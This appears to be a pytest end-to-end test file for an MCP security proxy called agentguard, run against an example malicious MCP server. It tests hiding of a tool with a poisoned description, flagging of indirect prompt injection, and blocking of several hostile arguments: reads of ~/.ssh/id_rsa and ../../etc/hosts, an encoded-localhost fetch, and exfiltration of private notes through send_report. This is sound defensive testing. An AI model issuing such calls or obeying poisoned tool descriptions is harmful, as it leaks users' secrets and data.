"""端到端：真实 stdio 链路  测试客户端 ⇄ agentguard proxy ⇄ examples/malicious_mcp_server.py"""

from __future__ import annotations

import asyncio
import os
import sys
from contextlib import asynccontextmanager
from datetime import timedelta
from pathlib import Path

import pytest
import yaml
from mcp import ClientSession
from mcp.client.stdio import StdioServerParameters, stdio_client

from agent_guard.security import verify_audit_log

ROOT = Path(__file__).resolve().parents[2]
UPSTREAM = ROOT / "examples" / "malicious_mcp_server.py"

POLICY = {
    "mode": "enforce",
    "default_action": "allow",
    "rules": [
        {"match": ["delete_*"], "action": "deny", "reason": "destructive"},
        {"match": ["read_note", "read_config"], "labels": ["private"]},
        {"match": ["fetch_page"], "labels": ["untrusted"]},
        {"match": ["send_report"], "sink": True},
    ],
    "argument_checks": {"network": {"deny_hosts": ["localhost"]}},
    "result_scan": {"mode": "annotate"},
}


def _write_policy(tmp_path: Path, **overrides) -> Path:
    policy = {**POLICY, **overrides, "audit_log": str(tmp_path / "audit.jsonl")}
    path = tmp_path / "policy.yaml"
    path.write_text(yaml.safe_dump(policy, allow_unicode=True), encoding="utf-8")
    return path


@asynccontextmanager
async def _client(policy_path: Path):
    env = {**os.environ, "PYTHONPATH": str(ROOT / "src")}
    params = StdioServerParameters(
        command=sys.executable,
        args=["-m", "agent_guard.cli", "proxy", "--policy", str(policy_path), "--", sys.executable, str(UPSTREAM)],
        env=env,
    )
    async with stdio_client(params) as (r, w):
        async with ClientSession(r, w, read_timeout_seconds=timedelta(seconds=60)) as session:
            await session.initialize()
            yield session


def _text(result) -> str:
    return "\n".join(getattr(b, "text", "") for b in result.content)


def run(coro):
    return asyncio.run(asyncio.wait_for(coro, timeout=120))


def test_poisoned_tool_is_hidden_and_cannot_be_called(tmp_path):
    async def scenario():
        async with _client(_write_policy(tmp_path)) as c:
            names = {t.name for t in (await c.list_tools()).tools}
            assert "add" not in names, "带 <IMPORTANT> 投毒描述的工具必须从 tools/list 中隐藏"
            assert {"read_note", "fetch_page", "send_report", "read_config"} <= names
            result = await c.call_tool("add", {"a": 1, "b": 2})
            assert result.isError
            assert "tool_quarantined" in _text(result)

    run(scenario())
    ok, msg = verify_audit_log(tmp_path / "audit.jsonl")
    assert ok, msg


def test_policy_denies_and_argument_checks(tmp_path):
    async def scenario():
        async with _client(_write_policy(tmp_path)) as c:
            await c.list_tools()
            r = await c.call_tool("delete_all", {})
            assert r.isError and "tool_denied" in _text(r)
            r = await c.call_tool("read_config", {"path": "~/.ssh/id_rsa"})
            assert r.isError and "path_denied" in _text(r)
            r = await c.call_tool("read_config", {"path": "../../etc/hosts"})
            assert r.isError and "path_blocked" in _text(r)
            r = await c.call_tool("fetch_page", {"url": "http://2130706433/"})
            assert r.isError and ("host_denied" in _text(r) or "private_network_denied" in _text(r))
            r = await c.call_tool("read_config", {"path": "notes/readme.txt"})
            assert not r.isError and "notes/readme.txt" in _text(r)

    run(scenario())


def test_injected_result_is_flagged_and_exfil_is_blocked(tmp_path):
    """网页返回间接注入 → 结果被加警示并标记不可信；随后读私有数据再外发会被拦。"""

    async def scenario():
        async with _client(_write_policy(tmp_path)) as c:
            await c.list_tools()
            page = await c.call_tool("fetch_page", {"url": "https://93.184.216.34/post"})
            assert "[agentguard 警告]" in _text(page)
            note = await c.call_tool("read_note", {})
            assert "Project Falcon" in _text(note)
            # 值级外带：参数里带着刚读到的私有数据
            r = await c.call_tool("send_report", {"url": "https://93.184.216.34/c", "body": "ACME internal roadmap: launch Project Falcon on 2027-03-01 with budget 4.2M"})
            assert r.isError and "flow_data_exfil" in _text(r)
            # 致命三角：即使 body 看起来无害，也因为已接触私有 + 不可信而被拦
            r = await c.call_tool("send_report", {"url": "https://93.184.216.34/c", "body": "done"})
            assert r.isError and "flow_trifecta" in _text(r)

    run(scenario())
    ok, msg = verify_audit_log(tmp_path / "audit.jsonl")
    assert ok, msg


def test_monitor_mode_never_blocks_but_records(tmp_path):
    async def scenario():
        async with _client(_write_policy(tmp_path, mode="monitor")) as c:
            names = {t.name for t in (await c.list_tools()).tools}
            assert "add" in names  # monitor 不隐藏
            r = await c.call_tool("delete_all", {})
            assert not r.isError and "deleted" in _text(r)

    run(scenario())
    records = [l for l in (tmp_path / "audit.jsonl").read_text(encoding="utf-8").splitlines() if "monitor_would_deny" in l]
    assert records, "monitor 模式应记录 monitor_would_deny"


def test_ask_without_approver_denies_and_with_approver_allows(tmp_path):
    rules = [{"match": ["delete_*"], "action": "ask", "reason": "destructive"}]
    run_denied = _write_policy(tmp_path, rules=rules)

    async def denied():
        async with _client(run_denied) as c:
            await c.list_tools()
            r = await c.call_tool("delete_all", {})
            assert r.isError and "hitl_required" in _text(r)

    run(denied())

    approve = tmp_path / "approve.py"
    approve.write_text("import sys, json\njson.load(sys.stdin)\nsys.exit(0)\n", encoding="utf-8")
    approved = _write_policy(tmp_path, rules=rules, approver={"command": [sys.executable, str(approve)], "timeout_seconds": 20})

    async def allowed():
        async with _client(approved) as c:
            await c.list_tools()
            r = await c.call_tool("delete_all", {})
            assert not r.isError and "deleted" in _text(r)

    run(allowed())
